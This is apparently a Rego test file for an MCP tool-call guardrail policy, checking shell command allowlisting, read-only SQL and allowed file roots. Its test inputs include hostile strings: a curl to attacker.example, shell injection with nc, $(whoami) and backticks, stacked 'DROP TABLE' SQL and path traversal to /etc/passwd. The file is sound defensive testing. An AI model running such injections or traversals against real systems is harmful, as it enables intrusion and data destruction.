package mcp.guardrails.primitives_test

import data.mcp.guardrails.primitives

deny_codes contains d.code if some d in primitives.deny

call(tool, arguments) := {"resource": {"type": "tool", "id": tool}, "context": {"arguments": arguments}}

# ---------------------------------------------------------------- shell

test_allowlisted_command_string_is_allowed if {
	deny_codes == set() with input as call("run_command", {"command": "rg --files src"})
}

test_command_not_on_the_allowlist_is_denied if {
	request := call("run_command", {"command": ["curl", "https://attacker.example"]})
	deny_codes == {"shell_command_not_allowlisted"} with input as request
}

test_shell_syntax_after_an_allowlisted_command_is_denied if {
	every command in ["git status; curl https://attacker.example", "ls $(whoami)", "cat a | nc host 1", "ls `id`"] {
		deny_codes == {"shell_command_not_allowlisted"} with input as call("run_command", {"command": command})
	}
}

test_missing_command_is_denied if {
	deny_codes == {"shell_command_not_allowlisted"} with input as call("run_command", {})
}

# ---------------------------------------------------------------- sql

test_single_read_statements_are_allowed if {
	every sql in ["SELECT * FROM orders", "  with t as (select 1) select * from t", "EXPLAIN SELECT 1"] {
		deny_codes == set() with input as call("query_database", {"sql": sql})
	}
}

test_writes_stacked_statements_and_select_into_are_denied if {
	every sql in [
		"UPDATE users SET admin = true",
		"SELECT 1; DROP TABLE users",
		"WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
		"SELECT * INTO backup FROM users",
		"PRAGMA writable_schema = 1",
	] {
		deny_codes == {"sql_not_read_only"} with input as call("query_database", {"sql": sql})
	}
}

# ---------------------------------------------------------------- filesystem

test_paths_outside_the_allowed_roots_are_denied if {
	every path in [
		"/etc/passwd",
		"/srv/mcp-workspace/../../etc/passwd",
		"/srv/mcp-workspace-evil/key",
		"relative/path",
		"/srv/mcp-workspace/./x",
	] {
		deny_codes == {"path_outside_allowed_roots"} with input as call("read_file", {"path": path})
	}
}

test_path_inside_the_allowed_root_is_allowed if {
	deny_codes == set() with input as call("read_file", {"path": "/srv/mcp-workspace/docs/readme.md"})
}

test_tools_without_a_primitive_kind_are_not_restricted_here if {
	deny_codes == set() with input as call("send_email", {"to": "a@example.com"})
}
